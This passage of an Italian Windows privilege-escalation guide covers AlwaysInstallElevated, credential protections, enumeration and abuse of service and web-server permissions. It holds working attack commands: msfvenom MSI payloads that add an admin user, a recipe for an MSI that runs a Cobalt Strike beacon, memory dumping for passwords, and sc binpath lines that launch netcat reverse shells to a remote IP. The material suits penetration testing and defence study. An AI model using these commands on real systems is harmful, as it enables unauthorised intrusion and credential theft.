Per ulteriori informazioni sul flusso dell’attacco, consulta [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Se** questi 2 valori del Registro sono **abilitati** (il valore è **0x1**), gli utenti con qualsiasi livello di privilegio possono **installare** (eseguire) file `*.msi` come NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Payload di Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Se hai una sessione Meterpreter, puoi automatizzare questa tecnica usando il modulo **`exploit/windows/local/always_install_elevated`**

### PowerUP

Usa il comando `Write-UserAddMSI` di PowerUp per creare nella directory corrente un binario MSI di Windows che consenta di elevare i privilegi. Questo script genera un programma di installazione MSI precompilato che richiede di aggiungere un utente o un gruppo (quindi sarà necessario l’accesso alla GUI):

```
Write-UserAddMSI
```

Esegui il binario creato per elevare i privilegi.

### MSI Wrapper

Leggi questa esercitazione per scoprire come creare un wrapper MSI usando questo strumento. Nota che puoi racchiudere un file "**.bat**" se vuoi **solo** **eseguire** **righe di comando**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Creare un MSI con WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Creare un MSI con Visual Studio

- **Genera** con Cobalt Strike o Metasploit un **nuovo payload TCP EXE per Windows** in `C:\privesc\beacon.exe`
- Apri **Visual Studio**, seleziona **Create a new project** e digita "installer" nella casella di ricerca. Seleziona il progetto **Setup Wizard** e fai clic su **Next**.
- Assegna un nome al progetto, ad esempio **AlwaysPrivesc**, usa **`C:\privesc`** come percorso, seleziona **colloca soluzione e progetto nella stessa directory** e fai clic su **Crea**.
- Fai clic su **Next** finché non arrivi al passaggio 3 di 4 (scelta dei file da includere). Fai clic su **Add** e seleziona il payload Beacon appena generato. Poi fai clic su **Finish**.
- Seleziona il progetto **AlwaysPrivesc** in **Esplora soluzioni** e, nella sezione **Proprietà**, modifica **TargetPlatform** da **x86** a **x64**.
  - Ci sono altre proprietà che puoi modificare, come **Autore** e **Produttore** , che possono far sembrare più legittima l'app installata.
- Fai clic con il pulsante destro del mouse sul progetto e seleziona **Visualizza > Azioni personalizzate**.
- Fai clic con il pulsante destro del mouse su **Installazione** e seleziona **Aggiungi azione personalizzata**.
- Fai doppio clic su **Cartella applicazione**, seleziona il file **beacon.exe** e fai clic su **OK**. In questo modo il payload beacon verrà eseguito non appena viene avviato il programma di installazione.
- In **Proprietà azione personalizzata**, imposta **Run64Bit** su **True**.
- Infine, **compilalo**.
  - Se viene visualizzato l'avviso `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, assicurati di impostare la piattaforma su x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Installazione MSI

Per eseguire l'**installazione** del file `.msi` dannoso in **background:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Per sfruttare questa vulnerabilità puoi usare: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus e rilevatori

### <span class="translation-source-anchor" id="audit-settings"></span>Impostazioni di controllo

Queste impostazioni determinano cosa viene **registrato**, quindi è opportuno prestare attenzione.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding: è utile sapere a quali destinazioni vengono inviati i log.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** è progettato per la **gestione delle password degli amministratori locali**, garantendo che ogni password sia **univoca, casuale e aggiornata regolarmente** sui computer aggiunti a un dominio. Queste password vengono archiviate in modo sicuro in Active Directory e possono essere consultate solo dagli utenti a cui sono state concesse autorizzazioni sufficienti tramite ACL, che consentono loro di visualizzare le password degli amministratori locali se autorizzati.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Se attivo, **le password in testo non crittografato vengono archiviate in LSASS** (Local Security Authority Subsystem Service).\
[**Ulteriori informazioni su WDigest in questa pagina**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Protezione LSA

A partire da **Windows 8.1**, Microsoft ha introdotto una protezione avanzata per l'autorità di sicurezza locale (LSA) per **impedire** ai processi non attendibili di tentare di **leggerne la memoria** o iniettarvi codice, proteggendo ulteriormente il sistema.\
[**Ulteriori informazioni sulla protezione LSA sono disponibili qui**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Credential Guard

**Credential Guard** è stato introdotto in **Windows 10**. Il suo scopo è proteggere le credenziali memorizzate su un dispositivo da minacce come gli attacchi pass-the-hash. [**Qui sono disponibili ulteriori informazioni su Credential Guard.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Credenziali memorizzate nella cache

Le **credenziali di dominio** vengono autenticate dalla **Local Security Authority** (LSA) e utilizzate dai componenti del sistema operativo. Quando i dati di accesso di un utente vengono autenticati da un pacchetto di sicurezza registrato, in genere vengono stabilite le credenziali di dominio dell'utente.\
[**Ulteriori informazioni sulle credenziali memorizzate nella cache sono disponibili qui**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Utenti e gruppi

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Enumerare utenti e gruppi

Verifica se i gruppi di cui fai parte dispongono di autorizzazioni interessanti

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Gruppi con privilegi

Se **appartieni a un gruppo con privilegi, potresti riuscire a elevare i tuoi privilegi**. Scopri qui di seguito quali sono i gruppi con privilegi e come sfruttarli per elevare i tuoi privilegi:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipolazione dei token

**Scopri di più** su cosa sia un **token** in questa pagina: [**Token di Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Consulta la pagina seguente per **scoprire i token interessanti** e come sfruttarli:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Utenti connessi / Sessioni

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Cartelle home

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Criteri delle password

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Ottenere il contenuto degli appunti

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Processi in esecuzione

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Autorizzazioni per file e cartelle

Per prima cosa, quando elenchi i processi **controlla se nella riga di comando del processo sono presenti password**.\
Verifica se puoi **sovrascrivere un file binario in esecuzione** o se disponi di autorizzazioni di scrittura sulla cartella del file binario, per sfruttare eventuali [**attacchi di DLL hijacking**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Controlla sempre se sono in esecuzione [**debugger di Electron/CEF/Chromium** : potresti sfruttarli per elevare i privilegi](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Un listener di un debugger potrebbe essere attivo solo per breve tempo, quindi la sua assenza da uno snapshot passivo delle porte non dimostra che non sia mai stato esposto. Correla ogni listener osservato con il relativo PID, il proprietario del processo e la possibilità per un utente con privilegi inferiori di raggiungerlo; il solo nome di un'applicazione o un flag di debug non dimostra l'esecuzione di codice tra utenti diversi. Mantieni passiva l'enumerazione di routine, senza inviare comandi al debugger.

**Verifica delle autorizzazioni dei file binari dei processi**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Verifica dei permessi delle cartelle dei file binari dei processi (**[**DLL Hijacking**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Directory dei preprocessori dinamici di Snort

Snort 2 può caricare librerie condivise da una `dynamicpreprocessor directory` dichiarata nella configurazione selezionata con `snort.exe -c <config>`. Per un'attività pianificata o un servizio che esegue Snort con un account diverso, esamina la configurazione esatta e l'ACL della directory dei moduli dichiarata. Se il tuo token consente di creare file in quella directory, il percorso merita di essere esaminato per una possibile esecuzione di codice al successivo caricamento dei moduli da parte dell'attività o del servizio. Verifica i privilegi effettivi dell'account di esecuzione, la configurazione attiva, la compatibilità dei moduli e le eventuali restrizioni di negazione o condivisione; una directory scrivibile, da sola, non dimostra un'escalation. [La documentazione dei preprocessori dinamici di Snort](https://www.snort.org/documents/dpx-readme) descrive il caricamento dei moduli in fase di esecuzione.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Servizio Web con privilegi elevati e radice dei documenti scrivibile

In un'installazione Apache su Windows, confronta il percorso dell'eseguibile del servizio e l'account di esecuzione con `DocumentRoot` nel file `httpd.conf` attivo. In una configurazione XAMPP convenzionale, esamina `C:\xampp\apache\conf\httpd.conf` e l'ACL della radice dei documenti configurata, spesso `C:\xampp\htdocs`. Se un utente con privilegi inferiori può creare file in quella radice mentre Apache è in esecuzione come `LocalSystem`, l'esecuzione di codice lato server può oltrepassare il confine dei privilegi dell'host. Verifica che il servizio sia in esecuzione, che venga servito il percorso esatto e che un gestore lato server elabori quel tipo di file; una radice scrivibile dimostra soltanto che è possibile creare file. Esamina le ACL senza scrivere un file di prova:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

In un'installazione WAMP convenzionale, il servizio potrebbe puntare a un percorso versionato come `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (o `C:\wamp\...` in una configurazione a 32 bit), con la configurazione nella cartella `conf\httpd.conf` e una radice predefinita `C:\wamp64\www` o `C:\wamp\www`. Verifica insieme l'immagine esatta del servizio, l'identità con cui viene eseguito, il `DocumentRoot` effettivo (incluse l'espansione di `${INSTALL_DIR}` e le sovrascritture dei virtual host) e l'ACL della radice. Una directory WAMP scrivibile non dimostra che Apache venga eseguito come `SYSTEM` o esegua il file inviato. [La documentazione di Apache spiega come un servizio Windows seleziona la configurazione](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Radice IIS scrivibile e identità di rete del pool di applicazioni

Per IIS, associa una directory fisica scrivibile a un **sito o un'applicazione attivi** in `applicationHost.config`, quindi identifica il pool configurato e il gestore lato server. Il codice inserito in una directory servita viene eseguito come il pool solo se IIS elabora quel tipo di file e il percorso è raggiungibile. Prima di considerare una directory scrivibile come un caso di esecuzione di codice, verifica l'accesso effettivo dell'utente corrente alla creazione di file, lo stato di esecuzione del sito, il gestore e le eventuali impostazioni specifiche del percorso.

La compilazione dinamica ASP.NET introduce un percorso separato da esaminare: i file generati nella directory di compilazione dell'applicazione. Per impostazione predefinita, si tratta di una directory `Temporary ASP.NET Files` all'interno dell'installazione di .NET Framework pertinente, ma `<compilation tempDirectory>` dell'applicazione può cambiarla. [Microsoft documenta la posizione e le sottodirectory specifiche delle applicazioni](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) e [consiglia di isolare le directory di compilazione quando i pool di applicazioni non si considerano attendibili](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Se un token con privilegi inferiori può modificare il codice sorgente generato nella cache dell'applicazione **specifica** , determina se l'applicazione lo ricompila con un'[identità del processo di lavoro](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) dotata di privilegi superiori. Un ACL di file o directory, da solo, non dimostra l'esecuzione di codice: correla la cache con l'applicazione attiva, il token effettivo e l'ACL, le impostazioni di compilazione, l'identità del processo e i tempi di un'eventuale ricompilazione. Esamina i metadati in sola lettura; non avviare la compilazione né modificare i file della cache durante l'enumerazione.

Un pool IIS configurato come `ApplicationPoolIdentity` o `NetworkService` si autentica comunemente alle risorse di dominio come **account del computer host**, anche se il suo token locale può avere privilegi limitati. `LocalSystem` dispone già di privilegi elevati localmente e usa anche l'account del computer in rete; `LocalService` presenta normalmente credenziali di rete anonime. Un pool `SpecificUser` usa invece l'account configurato. [Microsoft documenta questi tipi di identità](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) e [l'identità di rete del pool di applicazioni](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Un'impostazione di identità omessa può ereditare i valori predefiniti del pool, che variano tra le generazioni di IIS: determina quindi la configurazione effettiva invece di basarti sul nome del pool. Se l'esecuzione del codice raggiunge un pool con identità di rete dell'account computer, valuta i diritti di directory di quello **specifico computer** . [DCSync](../active-directory-methodology/dcsync.md) richiede diritti di replica sul contesto dei nomi del dominio; un ticket dell'account computer o il ruolo dell'host, da soli, non li dimostrano. L'enumerazione passiva dovrebbe esaminare configurazione e ACL senza caricare file, effettuare autenticazioni di rete o richiedere ticket.

Per un gestore ASP.NET leggibile che avvia un processo ausiliario, segui qualsiasi valore derivato dalla richiesta attraverso autenticazione, decrittazione, convalida e costruzione del comando. Un gestore che concatena un token decodificato in `ProcessStartInfo("cmd", "/c ...")` può consentire ai metacaratteri della shell di modificare il comando; [Microsoft documenta i caratteri speciali di `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Verifica che un chiamante non attendibile possa effettivamente influenzare il valore decodificato e raggiungere il gestore, quindi determina l'identità effettiva del pool di applicazioni o quella ottenuta tramite impersonificazione, nonché l'identità del processo figlio. Una riga di codice sorgente leggibile, un listener localhost o una debolezza nel formato del token, da soli, non dimostrano l'esecuzione di comandi con privilegi elevati. Esamina il codice sorgente e la configurazione del pool senza inviare richieste contraffatte né eseguire il processo ausiliario durante l'enumerazione passiva.

Per un servizio PHP su Windows, un percorso controllato dalla richiesta e passato a [`include` o `require`](https://www.php.net/manual/en/function.include.php) può eseguire un file PHP modificabile da un utente con privilegi inferiori usando l'identità del processo di lavoro. Conferma che la richiesta possa raggiungere quell'istruzione, che il percorso risolto identifichi un file modificabile dall'utente con privilegi inferiori e leggibile dal processo di lavoro, che le restrizioni PHP applicabili consentano l'inclusione e che il processo di lavoro venga effettivamente eseguito con privilegi superiori. Un listener loopback o un file modificabile, da soli, non dimostrano questa catena; esamina il codice sorgente, l'identità del servizio e gli ACL dei file senza invocare l'endpoint durante l'enumerazione passiva.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Ricerca di password in memoria

Puoi creare un dump della memoria di un processo in esecuzione con **procdump** di Sysinternals. Servizi come FTP conservano le **credenziali in chiaro in memoria**; prova a scaricare la memoria e a leggere le credenziali.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Applicazioni GUI non sicure

**Le applicazioni eseguite come SYSTEM potrebbero consentire a un utente di avviare CMD o esplorare le directory.**

Esempio: "Guida e supporto tecnico di Windows" (Windows + F1), cercare "prompt dei comandi", fare clic su "Fare clic per aprire il Prompt dei comandi"

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Importazione di file di progetto con privilegi elevati

Un'applicazione che apre automaticamente progetti da una directory di rilascio scrivibile da un utente con privilegi inferiori oltrepassa un confine di attendibilità dell'input con l'account dell'importatore. Esaminare il **percorso esatto scrivibile**, il processo o l'attività che lo apre, l'identità effettiva e la versione del parser. Un [problema storico di apertura/ripristino dei progetti di Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) consentiva l'uso di entità esterne XML nei metadati del progetto; un'entità di rete su Windows potrebbe causare un'autenticazione dall'account dell'importatore se le [norme per SMB in uscita e NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) lo consentono. Si tratta di un possibile vettore di esposizione delle credenziali, non di un accesso amministratore immediato: la risposta deve poter essere sfruttata tramite un percorso separato autorizzato o vulnerabile e le versioni correnti devono essere valutate in base al loro effettivo stato delle patch. Non aprire un progetto appositamente creato durante l'enumerazione passiva; esaminare il flusso di importazione e gli ACL.

## <span class="translation-source-anchor" id="services"></span>Servizi

Il diritto [`SC_MANAGER_CREATE_SERVICE` sull'oggetto Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) è distinto dai diritti su un servizio esistente. Una richiesta di accesso in sola lettura [`OpenSCManager` andata a buon fine](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) per tale diritto è un'indicazione da approfondire, non la prova che si possa eseguire un nuovo servizio. [`CreateService` restituisce un handle](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) con i diritti di accesso al servizio richiesti al momento della creazione; la successiva riapertura del servizio comporta un controllo di accesso separato e può non riuscire anche quando sarebbe stato possibile usare l'handle originale. Verificare separatamente il token locale o remoto effettivo, i diritti concessi all'handle, l'account del servizio, i criteri di avvio e il percorso dell'eseguibile. Non creare né avviare un servizio durante l'enumerazione passiva.

Per un percorso di installazione di un servizio remoto, correlare tali diritti SCM con una condivisione sul sistema di destinazione su cui lo **stesso accesso di rete** può scrivere, con l'ACL NTFS sottostante e con un percorso eseguibile locale utilizzabile dall'account del servizio. Un account non amministrativo può oltrepassare questo confine se sono presenti diritti SCM insolitamente ampi e il percorso di collocamento dei file; una condivisione amministrativa non è un prerequisito intrinseco. Il solo accesso in scrittura alla condivisione o la sola indicazione di poter creare un servizio tramite SCM non dimostrano che il nuovo servizio possa essere avviato con un'identità più privilegiata.

Un servizio esistente può richiamare un eseguibile di supporto all'avvio, all'arresto o durante un altro evento del ciclo di vita, anche quando tale eseguibile non è presente nel suo `ImagePath`. Se il nome dell'eseguibile di supporto viene risolto in una directory scrivibile da un utente con privilegi inferiori e il servizio viene eseguito con un'identità più privilegiata, un file di supporto mancante può essere sostituito, a determinate condizioni. Confermare il **codice effettivo del servizio o l'invocazione documentata dell'eseguibile di supporto**, il percorso dell'eseguibile risolto e l'ordine di ricerca, i diritti di creazione nella directory, l'identità del servizio e la disponibilità di un evento che ne attivi il ciclo di vita. Una directory del servizio scrivibile o un file mancante, da soli, non dimostrano che il servizio carichi quel file; durante una verifica passiva non si deve avviare né arrestare il servizio.

Per un servizio esistente, [`SERVICE_START` consente di fornire argomenti a `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); è distinto da [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Esaminare il codice o l'interfaccia documentata del servizio prima di considerare il diritto di avvio qualcosa di più di un diritto di controllo. Se usa un argomento scelto dal chiamante come percorso di log o esportazione, verificare l'identità del servizio, il flusso esatto dall'argomento alla scrittura, le restrizioni sui percorsi e le autorizzazioni del **file creato**. Una scrittura in una directory protetta può diventare un'escalation solo in presenza di un consumer o loader privilegiato separato che accetti quel file; un log scrivibile o il solo diritto di avvio non sono sufficienti. L'inventario passivo non dovrebbe avviare il servizio né creare un file di prova.

Per un agente di monitoraggio NSClient++, un file `nsclient.ini` leggibile è un **indizio per l'analisi della configurazione**: potrebbe contenere credenziali web, mentre `boot.ini` può reindirizzare la configurazione altrove. Verificare l'account effettivo del servizio, il listener WEB e i criteri di accesso, nonché se il ruolo autenticato può modificare impostazioni o script. L'esecuzione con privilegi richiede inoltre `CheckExternalScripts` (o un altro percorso di esecuzione abilitato), un diritto effettivo di registrare o modificare un comando e un trigger che lo esegua con l'identità del servizio. Un listener limitato al loopback può comunque essere raggiungibile da un utente locale, ma il percorso del file, la password o il solo listener non dimostrano la presenza di tali diritti. Esaminare metadati e autorizzazioni senza visualizzare segreti né invocare l'API web durante l'enumerazione passiva. Consultare il [layout dei file di NSClient++](https://nsclient.org/docs/concepts/file-layout/), le [indicazioni sulla sicurezza di web e script](https://nsclient.org/docs/setup/securing/) e la [configurazione degli script esterni](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Per un servizio il cui `ImagePath` è `nssm.exe`, esaminare l'account effettivo con cui viene eseguito e il relativo valore `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM vi memorizza l'applicazione figlia](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), mentre `AppDirectory` è la directory di lavoro configurata. Verificare gli ACL dell'eseguibile figlio e della directory padre prima di considerare le autorizzazioni del wrapper come l'intero perimetro di sicurezza del servizio. Un endpoint WCF o SOAP locale esposto da tale processo figlio costituisce un indizio di analisi separato: verificare che l'utente con privilegi inferiori possa raggiungere il listener, che l'operazione esatta accetti il suo input e che il processo figlio del servizio esegua l'operazione non sicura con un'identità di livello superiore. L'account del servizio, un URL di endpoint o un percorso scrivibile, da soli, non dimostrano un'escalation; evitare di invocare operazioni del servizio durante l'enumerazione passiva.

Per un'operazione WCF personalizzata, seguire una stringa controllata dal chiamante fino a un eventuale runspace PowerShell. [`Pipeline.Commands.AddScript` aggiunge testo di script](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), e [`Pipeline.Invoke` esegue la pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Un [`netTcpBinding` con credenziali di trasporto Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentica il client, ma l'autorizzazione a chiamare quella **specifica** operazione e l'identità effettiva del runspace devono essere verificate separatamente. Un percorso dall'input di un chiamante con privilegi inferiori a `AddScript` eseguito con un'identità di servizio superiore costituisce un confine di esecuzione del codice; una porta in ascolto, un client autenticato o un metodo inutilizzato in un assembly non correlato, da soli, non sono prove. Esaminare staticamente il servizio distribuito, il contratto, le autorizzazioni e le impostazioni di impersonificazione, senza invocare l'endpoint durante l'enumerazione.

I trigger dei servizi consentono a Windows di avviare un servizio al verificarsi di determinate condizioni (attività su named pipe/endpoint RPC, eventi ETW, disponibilità di IP, arrivo di dispositivi, aggiornamento dei criteri di gruppo e così via). Anche senza i diritti SERVICE_START, spesso è possibile avviare servizi privilegiati attivando i relativi trigger. Consultare qui le tecniche di enumerazione e attivazione:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Servizio di raccolta diagnostica di Visual Studio

Le installazioni di Visual Studio con gli strumenti C/C++ possono includere `VSStandardCollectorService150`, un servizio diagnostico configurato per essere eseguito come `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) ha sfruttato una race condition tra un junction e un collegamento dell’object manager per reindirizzare il ripristino di una DACL del servizio. L’escalation dimostrata richiedeva anche un percorso di riparazione MSI utilizzabile per Visual Studio Setup WMI Provider e la relativa destinazione `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Il componente è stato corretto a gennaio 2024.

Per un triage passivo, esamina l’account e il percorso del binario di quel servizio, verifica se il percorso del compilatore Setup WMI esiste e controlla lo stato delle patch del componente installato. La sola presenza di una voce del servizio, della versione del prodotto Visual Studio o di un file del compilatore non dimostra che l’host sia vulnerabile. L’ispezione non richiede l’avvio del servizio né l’esecuzione di una riparazione.

Ottieni un elenco dei servizi:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Autorizzazioni

Puoi usare **sc** per ottenere informazioni su un servizio

```bash
sc qc <service_name>
```

Si consiglia di usare il binario **accesschk** di _Sysinternals_ per verificare il livello di privilegi richiesto per ogni servizio.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Si consiglia di verificare se "Authenticated Users" può modificare qualche servizio:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Puoi scaricare accesschk.exe per XP da qui](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Abilitare un servizio

Se si verifica questo errore (ad esempio con SSDPSRV):

_Si è verificato l’errore di sistema 1058._\
_Impossibile avviare il servizio perché è disabilitato o perché non vi sono dispositivi abilitati associati._

Puoi abilitarlo usando

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Considera che il servizio upnphost dipende da SSDPSRV per funzionare (per XP SP1)**

**Un’altra soluzione alternativa** a questo problema consiste nell’eseguire:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modificare il percorso del binario del servizio**

Nello scenario in cui il gruppo "Authenticated users" dispone dell’autorizzazione **SERVICE_ALL_ACCESS** su un servizio, è possibile modificare il file binario eseguibile del servizio. Per modificarlo ed eseguirlo, usa **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Riavviare il servizio

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

È possibile ottenere l’escalation dei privilegi tramite diverse autorizzazioni:

- **SERVICE_CHANGE_CONFIG**: consente di riconfigurare il binario del servizio.
- **WRITE_DAC**: consente di riconfigurare le autorizzazioni, permettendo così di modificare la configurazione del servizio.
- **WRITE_OWNER**: consente di acquisire la proprietà e riconfigurare le autorizzazioni.
- **GENERIC_WRITE**: eredita la possibilità di modificare le configurazioni del servizio.
- **GENERIC_ALL**: eredita anch'esso la possibilità di modificare le configurazioni del servizio.

Per rilevare e sfruttare questa vulnerabilità, è possibile utilizzare _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Autorizzazioni deboli sui file binari dei servizi

Se un servizio viene eseguito come **`LocalSystem`**, **`LocalService`**, **`NetworkService`** o con un account di dominio privilegiato, ma **gli utenti con privilegi limitati possono modificare il file EXE del servizio o la cartella che lo contiene**, spesso è possibile dirottare il servizio **sostituendo il file binario e riavviando il servizio**.

**Verifica se puoi modificare il binario eseguito da un servizio** o se hai **permessi di scrittura sulla cartella** in cui si trova il binario ([**DLL Hijacking**](dll-hijacking/index.html)).\
Puoi individuare tutti i file binari eseguiti dai servizi con **wmic** (non in system32) e verificare le tue autorizzazioni con **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Puoi anche utilizzare **sc** e **icacls**:

```bash
sc qc <service_name>
